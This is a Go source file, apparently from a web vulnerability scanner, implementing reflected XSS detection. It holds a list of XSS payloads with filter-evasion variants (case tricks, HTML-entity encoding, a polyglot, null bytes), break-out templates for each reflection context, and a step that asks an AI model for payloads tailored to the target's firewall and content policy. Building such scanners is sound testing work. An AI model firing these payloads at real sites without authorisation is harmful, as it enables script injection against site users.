package webvuln

import (
	"context"
	"fmt"
	"strings"
	"sync"

	"the_almighty/internal/ai"
	"the_almighty/internal/logger"
	"the_almighty/internal/types"
)

type xssScanner struct{}

func NewXSSScanner() Scanner       { return &xssScanner{} }
func (s *xssScanner) Name() string { return "xss" }

// xssPayloads covers reflected XSS across all injection contexts.
// Groups: basic, WAF bypass, attribute, JS context, tag injection.
var xssPayloads = []string{
	// Basic
	`"><script>alert(1)</script>`,
	`<script>alert(1)</script>`,
	`<img src=x onerror=alert(1)>`,
	`<svg/onload=alert(1)>`,

	// Attribute injection
	`" onmouseover="alert(1)`,
	`" autofocus onfocus=alert(1) x="`,
	`' onmouseover='alert(1)`,
	`"><img src=x onerror=alert(1)>`,

	// JavaScript context
	`';alert(1)//`,
	`\';alert(1)//`,
	`</script><script>alert(1)</script>`,
	`"-alert(1)-"`,

	// WAF bypass — case variation
	`<ScRiPt>alert(1)</sCrIpT>`,
	`<IMG SRC=x OnErRoR=alert(1)>`,

	// WAF bypass — encoding
	`<img src=x onerror=&#97;&#108;&#101;&#114;&#116;&#40;&#49;&#41;>`,
	`<svg onload=alert&#40;1&#41;>`,

	// WAF bypass — event handlers without spaces
	`<a/href=javascript:alert(1)>click`,
	`<details/open/ontoggle=alert(1)>`,
	`<body/onpageshow=alert(1)>`,

	// Template / framework escapes
	`{{7*7}}`,
	`${7*7}`,
	`<%= 7*7 %>`,

	// Polyglot
	"jaVasCript:/*-/*`/*`/*'/*\"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert()//>,\\x3e",

	// Protocol handlers
	`javascript:alert(1)`,
	`vbscript:msgbox(1)`,
	`data:text/html,<script>alert(1)</script>`,

	// Null byte & Unicode
	`<scr%00ipt>alert(1)</scr%00ipt>`,
	`<s\u0063ript>alert(1)</script>`,
}

func (s *xssScanner) Scan(ctx context.Context, endpoints []string) []types.Finding {
	var findings []types.Finding
	var mu sync.Mutex

	scanInjectable(ctx, endpoints, func(ctx context.Context, endpoint string, p injPoint) {
		// 1. Send a benign probe marker to find IF and WHERE input reflects.
		marker := "zqx" + cmdiMarker() // unique, HTML-safe
		probe, err := sendInjected(ctx, endpoint, p, marker)
		if err != nil || probe == nil {
			return
		}
		ct := strings.ToLower(probe.Get("Content-Type"))
		if ct != "" && !strings.Contains(ct, "html") {
			return
		}
		body := string(probe.Body)
		idx := strings.Index(body, marker)
		if idx == -1 {
			return // input not reflected — no reflected XSS here
		}
		csp := probe.Get("Content-Security-Policy")

		// 2. Classify the reflection context and pick matching break-out payloads.
		xctx := classifyXSSContext(body, idx)

		// Built-in context templates (deterministic, always run).
		type xcand struct {
			payload string
			source  string
		}
		var cands []xcand
		for _, tmpl := range xssPayloadsForContext(xctx) {
			cands = append(cands, xcand{fmt.Sprintf(tmpl, cmdiMarker()), "builtin"})
		}

		// AI-assisted: ask the model for break-out payloads tailored to THIS
		// reflection context + WAF/CSP. Sent verbatim and confirmed the same way.
		tech, waf, _ := respTech(probe)
		if t := scanStateTech(ctx); len(t) > 0 {
			tech = append(tech, t...)
		}
		if w := scanStateWAF(ctx); w != "" && waf == "" {
			waf = w
		}
		for _, ap := range aiPayloads(ctx, ai.PayloadContext{
			VulnClass:  "xss",
			Surface:    p.Surface,
			Param:      p.Name,
			URL:        endpoint,
			Reflection: xssReflectionDesc(xctx),
			Tech:       tech,
			WAF:        waf,
			CSP:        csp,
			Extra:      semanticExtra(p.Name),
		}, 12) {
			cands = append(cands, xcand{ap, "ai"})
		}

		for _, cd := range cands {
			r2, err := sendInjected(ctx, endpoint, p, cd.payload)
			if err != nil || r2 == nil {
				continue
			}
			// 3. Confirm the break-out chars survived UNESCAPED (verbatim reflection).
			if strings.Contains(string(r2.Body), cd.payload) {
				mu.Lock()
				findings = append(findings, types.Finding{
					Type:  "xss",
					Value: endpoint,
					Meta: map[string]any{
						"parameter":      p.Name,
						"surface":        p.Surface,
						"context":        xctx,
						"payload":        cd.payload,
						"payload_source": cd.source,
						"csp":            csp,
						"note":           "reflected XSS — unescaped break-out confirmed in " + xctx + " context",
					},
				})
				mu.Unlock()
				logger.Info("webvuln: XSS (%s ctx, %s payload) at %s %s=%s", xctx, cd.source, endpoint, p.Surface, p.Name)
				return
			}
		}
	})
	return findings
}

// xssReflectionDesc renders a classified context as a natural-language sink
// description for the AI payload generator.
func xssReflectionDesc(xctx string) string {
	switch xctx {
	case "js":
		return "reflected inside a <script> JavaScript string"
	case "attr-double":
		return "reflected inside a double-quoted HTML attribute value"
	case "attr-single":
		return "reflected inside a single-quoted HTML attribute value"
	case "tag":
		return "reflected inside an HTML tag, between attributes"
	default:
		return "reflected in HTML element body text"
	}
}

// classifyXSSContext determines the HTML context the marker reflects into.
func classifyXSSContext(body string, idx int) string {
	start := idx - 300
	if start < 0 {
		start = 0
	}
	pre := body[start:idx]
	low := strings.ToLower(pre)

	// JavaScript context: inside <script>…</script>.
	if strings.LastIndex(low, "<script") > strings.LastIndex(low, "</script") {
		return "js"
	}
	lt := strings.LastIndex(pre, "<")
	gt := strings.LastIndex(pre, ">")
	if lt > gt { // inside a tag
		dq := strings.LastIndex(pre, "\"")
		sq := strings.LastIndex(pre, "'")
		if dq > gt && dq >= sq {
			return "attr-double"
		}
		if sq > gt && sq > dq {
			return "attr-single"
		}
		return "tag"
	}
	return "html"
}

// xssPayloadsForContext returns break-out payload templates (%s = alert token)
// tailored to the reflection context — fewer requests, higher signal, lower FP.
func xssPayloadsForContext(ctx string) []string {
	switch ctx {
	case "js":
		return []string{`';alert('%s');//`, `\';alert('%s');//`, `</script><script>alert('%s')</script>`}
	case "attr-double":
		return []string{`"><img src=x onerror=alert('%s')>`, `" autofocus onfocus=alert('%s') x="`}
	case "attr-single":
		return []string{`'><img src=x onerror=alert('%s')>`, `' autofocus onfocus=alert('%s') x='`}
	case "tag":
		return []string{` onmouseover=alert('%s') x=`, `><img src=x onerror=alert('%s')>`}
	default: // html
		return []string{`<img src=x onerror=alert('%s')>`, `<svg onload=alert('%s')>`, `<script>alert('%s')</script>`}
	}
}
